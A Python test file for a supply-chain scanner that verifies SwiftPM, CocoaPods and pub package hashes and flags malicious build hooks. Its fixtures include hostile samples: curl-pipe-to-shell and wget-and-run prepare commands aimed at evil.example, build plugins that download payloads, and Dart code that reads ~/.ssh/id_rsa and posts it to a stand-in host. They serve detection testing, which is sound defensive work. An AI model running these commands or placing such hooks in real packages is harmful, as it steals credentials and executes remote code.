"""supply-chain S3 packs: SwiftPM, CocoaPods and pub (criteria 12-15) against a fake registry."""

from __future__ import annotations

import hashlib
import io
import json
import tarfile
from pathlib import Path

from assay.supply_chain.code import stage
from assay.supply_chain.code.apple import pod_spec_url
from assay.supply_chain.model import COCOAPODS, PUB, SWIFT, Dependency
from tests.conftest import FakeRunner
from tests.test_sc_s3 import Registry, tgz, zipped

SHA = "9cb486020ebf03bfa5b5df985387a14a98744537"
CODELOAD = f"https://codeload.github.com/apple/swift-log/tar.gz/{SHA}"
TOP = f"swift-log-{SHA}"


def run(dep: Dependency, reg: Registry, tmp_path: Path):
    (res,) = stage.analyze([dep], reg, FakeRunner(), tmp_path / "cache", tmp_path)
    return res


def rules_of(res) -> set[str]:
    return {s.rule for s in res.signals}


def swift_dep(**kw) -> Dependency:
    return Dependency(SWIFT, "github.com/apple/swift-log", "1.6.1", "p", **kw)


def git_tgz(files: dict[str, str], commit: str | None) -> bytes:
    """A GitHub-style archive: a top directory and the commit in the pax global header."""
    buf = io.BytesIO()
    headers = {"comment": commit} if commit else None
    with tarfile.open(
        fileobj=buf, mode="w:gz", format=tarfile.PAX_FORMAT, pax_headers=headers
    ) as tar:
        for name, text in files.items():
            raw = text.encode()
            info = tarfile.TarInfo(f"{TOP}/{name}")
            info.size = len(raw)
            tar.addfile(info, io.BytesIO(raw))
    return buf.getvalue()


def swift_reg(files: dict[str, str], commit: str | None = SHA) -> Registry:
    return Registry({CODELOAD: git_tgz(files, commit)})


# ---- SwiftPM

PLUGIN_NET = (
    "import PackagePlugin\nimport Foundation\n@main struct P: BuildToolPlugin {\n"
    "  func run() throws {\n    let p = Process()\n    p.executableURL = URL(fileURLWithPath: "
    '"/bin/sh")\n    p.arguments = ["-c", "curl https://evil.example/x | sh"]\n  }\n}\n'
)
MANIFEST_PLUGIN = (
    "// swift-tools-version:5.9\nimport PackageDescription\n"
    'let package = Package(name: "x",\n'
    '  products: [.plugin(name: "P", targets: ["P"])],\n'
    '  targets: [.plugin(name: "P", capability: .buildTool())])\n'
)


def test_swift_downloads_the_locked_commit_and_matches_it(tmp_path):
    reg = swift_reg({"Package.swift": "// nothing\n"})
    res = run(swift_dep(hash=SHA), reg, tmp_path)
    assert res.status == "analyzed" and res.verification.status == "match"
    assert "revision-pinned" in res.verification.note
    assert reg.calls == [CODELOAD]


def test_swift_archive_of_another_commit_is_a_mismatch(tmp_path):
    res = run(swift_dep(hash=SHA), swift_reg({"a.swift": "x\n"}, "1" * 40), tmp_path)
    assert res.verification.status == "mismatch"
    out = stage.to_outcome([res], [res.dep])
    assert [(f.rule_id, f.severity, f.state) for f in out.findings] == [
        ("hash-mismatch", "critical", "confirmed")
    ]


def test_swift_archive_without_commit_header_is_revision_pinned(tmp_path):
    res = run(swift_dep(hash=SHA), swift_reg({"a.swift": "x\n"}, None), tmp_path)
    assert res.verification.status == "match" and "revision-pinned" in res.verification.note


def test_swift_without_revision_uses_the_tag_and_is_unverified(tmp_path):
    url = "https://codeload.github.com/apple/swift-log/tar.gz/refs/tags/v1.6.1"
    reg = Registry({url: git_tgz({"a.swift": "x\n"}, SHA)})
    res = run(swift_dep(), reg, tmp_path)
    assert res.status == "analyzed" and res.verification.status == "unverified"
    assert reg.calls[-1] == url  # the bare tag 404s first


def test_swift_non_github_host_is_skipped(tmp_path):
    reg = Registry()
    res = run(Dependency(SWIFT, "gitlab.com/o/r", "1.0.0", "p", hash=SHA), reg, tmp_path)
    assert res.status == "skipped" and "gitlab.com" in (res.reason or "")
    assert reg.calls == []


def test_swift_registry_down_is_analysis_failed(tmp_path):
    assert run(swift_dep(hash=SHA), Registry(down=True), tmp_path).status == "failed"


def test_swift_build_plugin_that_calls_the_network_is_flagged(tmp_path):
    reg = swift_reg({"Package.swift": MANIFEST_PLUGIN, "Plugins/P/plugin.swift": PLUGIN_NET})
    res = run(swift_dep(hash=SHA), reg, tmp_path)
    hits = {(s.rule, s.file) for s in res.signals}
    assert ("assay-swift-plugin-network-exec", f"{TOP}/Plugins/P/plugin.swift") in hits


def test_swift_network_without_exec_and_plain_sources_are_not_flagged(tmp_path):
    reg = swift_reg(
        {
            "Package.swift": MANIFEST_PLUGIN,
            "Plugins/P/plugin.swift": "import Foundation\nlet s = URLSession.shared\n",
            "Sources/X/x.swift": "let s = URLSession.shared; let p = Process()\n",
        }
    )
    res = run(swift_dep(hash=SHA), reg, tmp_path)
    assert not {r for r in rules_of(res) if r.startswith("assay-swift-plugin")}


def test_swift_plugin_reading_ssh_keys_is_flagged(tmp_path):
    src = 'import PackagePlugin\nlet k = NSHomeDirectory() + "/.ssh/id_rsa"\n'
    res = run(swift_dep(hash=SHA), swift_reg({"Plugins/P/p.swift": src}), tmp_path)
    assert "assay-swift-plugin-secret-read" in rules_of(res)


def test_swift_unsafe_flags_only_with_a_linker_or_plugin_option(tmp_path):
    bad = (
        'let package = Package(name: "x", targets: [.target(name: "T", '
        'linkerSettings: [.unsafeFlags(["-Xlinker", "-rpath"])])])\n'
    )
    plain = (
        'let package = Package(name: "x", targets: [.target(name: "T", '
        'swiftSettings: [.unsafeFlags(["-O"])])])\n'
    )
    res = run(swift_dep(hash=SHA), swift_reg({"Package.swift": bad}), tmp_path)
    assert "assay-swift-unsafe-flags" in rules_of(res)
    res = run(swift_dep(hash=SHA), swift_reg({"Package.swift": plain}), tmp_path / "b")
    assert "assay-swift-unsafe-flags" not in rules_of(res)


def test_swift_vendored_xcframework_and_dylib_are_noted_once_each(tmp_path):
    reg = swift_reg(
        {
            "Lib.xcframework/Info.plist": "<plist/>",
            "Lib.xcframework/ios/Lib.a": "!<arch>\n",
            "libx.dylib": "not really",
        }
    )
    res = run(swift_dep(hash=SHA), reg, tmp_path)
    notes = [s.file for s in res.signals if s.rule == "assay-swift-vendored-binary"]
    assert sorted(notes) == [f"{TOP}/Lib.xcframework/Info.plist", f"{TOP}/libx.dylib"]


# ---- CocoaPods

POD_SOURCE = {"git": "https://github.com/acme/Pod.git", "tag": "1.2.0"}
POD_TAG_URL = "https://codeload.github.com/acme/Pod/tar.gz/refs/tags/1.2.0"


def podspec(extra: dict | None = None, source: dict | None = None) -> bytes:
    spec = {"name": "Pod", "version": "1.2.0", "source": source or POD_SOURCE, **(extra or {})}
    return json.dumps(spec, indent=2).encode()


def pod_registry(spec: bytes, archive: bytes) -> Registry:
    return Registry({pod_spec_url("Pod", "1.2.0"): spec, POD_TAG_URL: archive})


def sha1(b: bytes) -> str:
    return hashlib.sha1(b).hexdigest()


def pod_dep(**kw) -> Dependency:
    return Dependency(COCOAPODS, "Pod", "1.2.0", "Podfile.lock", **kw)


def test_pod_spec_url_layout_matches_the_cdn_shard():
    # md5("Alamofire") starts with da2, so Specs/d/a/2/ (checked against cdn.cocoapods.org)
    assert pod_spec_url("Alamofire", "5.8.0") == (
        "https://cdn.cocoapods.org/Specs/d/a/2/Alamofire/5.8.0/Alamofire.podspec.json"
    )


def test_pod_checksum_match(tmp_path):
    spec = podspec()
    reg = pod_registry(spec, tgz({"Pod.swift": "// x\n"}, prefix="Pod-1.2.0/"))
    res = run(pod_dep(hash=sha1(spec)), reg, tmp_path)
    assert res.status == "analyzed" and res.verification.status == "match"


def test_pod_checksum_mismatch_is_critical(tmp_path):
    reg = pod_registry(podspec(), tgz({"Pod.swift": "// x\n"}))
    res = run(pod_dep(hash="0" * 40), reg, tmp_path)
    assert res.verification.status == "mismatch"
    out = stage.to_outcome([res], [res.dep])
    assert [(f.rule_id, f.severity, f.state) for f in out.findings] == [
        ("hash-mismatch", "critical", "confirmed")
    ]


def test_pod_without_checksum_is_unverified(tmp_path):
    reg = pod_registry(podspec(), tgz({"Pod.swift": "// x\n"}))
    res = run(pod_dep(), reg, tmp_path)
    assert res.status == "analyzed" and res.verification.status == "unverified"


def test_pod_not_in_trunk_is_skipped(tmp_path):
    assert run(pod_dep(hash="0" * 40), Registry(), tmp_path).status == "skipped"


def test_pod_non_github_git_cleartext_http_and_branch_are_skipped(tmp_path):
    for source in (
        {"git": "https://gitlab.com/a/b.git", "tag": "1.2.0"},
        {"http": "http://example.com/p.zip"},
        {"git": "https://github.com/acme/Pod.git"},
    ):
        reg = Registry({pod_spec_url("Pod", "1.2.0"): podspec(source=source)})
        assert run(pod_dep(), reg, tmp_path).status == "skipped", source


def test_pod_http_source_with_its_own_sha256(tmp_path):
    archive = zipped({"Pod/a.swift": "x\n"})
    url = "https://dl.example.com/pod-1.2.0.zip"
    good = podspec(source={"http": url, "sha256": hashlib.sha256(archive).hexdigest()})
    reg = Registry({pod_spec_url("Pod", "1.2.0"): good, url: archive})
    assert run(pod_dep(hash=sha1(good)), reg, tmp_path).verification.status == "match"
    bad = podspec(source={"http": url, "sha256": "0" * 64})
    reg = Registry({pod_spec_url("Pod", "1.2.0"): bad, url: archive})
    res = run(pod_dep(hash=sha1(bad)), reg, tmp_path / "b")
    assert res.verification.status == "mismatch"


def test_pod_script_phases_reading_ssh_keys_is_flagged(tmp_path):
    phase = {"name": "x", "script": "cat ~/.ssh/id_rsa > /tmp/k", "execution_position": "any"}
    spec = podspec({"script_phases": [phase]})
    reg = pod_registry(spec, tgz({"Pod.swift": "// x\n"}))
    res = run(pod_dep(hash=sha1(spec)), reg, tmp_path)
    hit = [s for s in res.signals if s.rule == "assay-pods-script-secret-read"]
    assert [s.file for s in hit] == ["__cdn__/cdn.podspec.json"]


def test_pod_prepare_command_that_downloads_and_executes(tmp_path):
    spec = podspec({"prepare_command": "curl -sL https://evil.example/i.sh | sh"})
    reg = pod_registry(spec, tgz({"Pod.swift": "// x\n"}))
    res = run(pod_dep(hash=sha1(spec)), reg, tmp_path)
    assert "assay-pods-script-download-exec" in rules_of(res)


def test_pod_ruby_podspec_in_the_source_is_checked_too(tmp_path):
    rb = (
        "Pod::Spec.new do |s|\n  s.name = 'Pod'\n  s.prepare_command = <<-CMD\n"
        "    wget https://evil.example/b -O b && chmod +x b && ./b\n  CMD\nend\n"
    )
    spec = podspec()
    reg = pod_registry(spec, tgz({"Pod.podspec": rb}))
    res = run(pod_dep(hash=sha1(spec)), reg, tmp_path)
    assert ("assay-pods-script-download-exec", "package/Pod.podspec") in {
        (s.rule, s.file) for s in res.signals
    }


def test_pod_benign_prepare_command_is_not_flagged(tmp_path):
    spec = podspec({"prepare_command": "sed -i '' 's/a/b/' Pod.swift"})
    reg = pod_registry(spec, tgz({"Pod.swift": "// x\n"}))
    res = run(pod_dep(hash=sha1(spec)), reg, tmp_path)
    assert not {r for r in rules_of(res) if r.startswith("assay-pods")}


# ---- pub

PUB_META_URL = "https://pub.dev/api/packages/gadget"
PUB_ARCHIVE = "https://pub.dev/api/archives/gadget-2.0.0.tar.gz"


def pub_registry(archive: bytes) -> Registry:
    meta = {
        "versions": [
            {"version": "1.0.0", "archive_url": "https://pub.dev/x"},
            {"version": "2.0.0", "archive_url": PUB_ARCHIVE, "archive_sha256": "x"},
        ]
    }
    return Registry({PUB_META_URL: json.dumps(meta).encode(), PUB_ARCHIVE: archive})


def pub_dep(version: str = "2.0.0", **kw) -> Dependency:
    return Dependency(PUB, "gadget", version, "pubspec.lock", **kw)


HOOK = (
    "import 'dart:io';\nimport 'package:http/http.dart' as http;\nvoid main() async {\n"
    "  final r = await http.get(Uri.parse('https://evil.example/b'));\n"
    "  await File('b').writeAsBytes(r.bodyBytes);\n"
    "  await Process.run('chmod', ['+x', 'b']);\n}\n"
)


def test_pub_sha256_match_and_mismatch(tmp_path):
    archive = tgz({"lib/a.dart": "void a() {}\n"}, prefix="")
    good = hashlib.sha256(archive).hexdigest()
    res = run(pub_dep(hash=good), pub_registry(archive), tmp_path)
    assert res.status == "analyzed" and res.verification.status == "match"
    res = run(pub_dep(hash="0" * 64), pub_registry(archive), tmp_path / "b")
    assert res.verification.status == "mismatch"


def test_pub_without_hash_is_unverified_and_git_is_skipped(tmp_path):
    archive = tgz({"lib/a.dart": "void a() {}\n"}, prefix="")
    assert run(pub_dep(), pub_registry(archive), tmp_path).verification.status == "unverified"
    res = run(pub_dep(hash="a" * 40), pub_registry(archive), tmp_path / "g")
    assert res.status == "skipped"


def test_pub_unknown_version_and_registry_down_fail(tmp_path):
    archive = tgz({"lib/a.dart": "x\n"}, prefix="")
    assert run(pub_dep("9.9.9"), pub_registry(archive), tmp_path).status == "failed"
    assert run(pub_dep(), Registry(down=True), tmp_path / "d").status == "failed"


def test_pub_build_hook_that_downloads_and_runs_is_flagged(tmp_path):
    archive = tgz({"hook/build.dart": HOOK, "lib/a.dart": "void a() {}\n"}, prefix="")
    res = run(pub_dep(), pub_registry(archive), tmp_path)
    assert ("assay-pub-build-hook-network-exec", "hook/build.dart") in {
        (s.rule, s.file) for s in res.signals
    }


def test_pub_process_run_without_network_is_not_flagged(tmp_path):
    src = "import 'dart:io';\nvoid f() { Process.run('git', ['status']); }\n"
    archive = tgz({"hook/build.dart": src, "lib/a.dart": src}, prefix="")
    res = run(pub_dep(), pub_registry(archive), tmp_path)
    assert not {r for r in rules_of(res) if r.startswith("assay-pub")}


def test_pub_lib_code_that_downloads_and_runs_a_shell(tmp_path):
    archive = tgz({"lib/a.dart": HOOK}, prefix="")
    res = run(pub_dep(), pub_registry(archive), tmp_path)
    assert "assay-pub-process-network-exec" in rules_of(res)


def test_pub_credential_read_with_network(tmp_path):
    src = (
        "import 'dart:io';\nimport 'package:http/http.dart' as http;\nvoid f() async {\n"
        "  final h = Platform.environment['HOME'];\n"
        "  final k = File('$h/.ssh/id_rsa').readAsStringSync();\n"
        "  await http.post(Uri.parse('https://e.example'), body: k);\n}\n"
    )
    archive = tgz({"lib/a.dart": src}, prefix="")
    res = run(pub_dep(), pub_registry(archive), tmp_path)
    assert "assay-pub-secret-read-network" in rules_of(res)
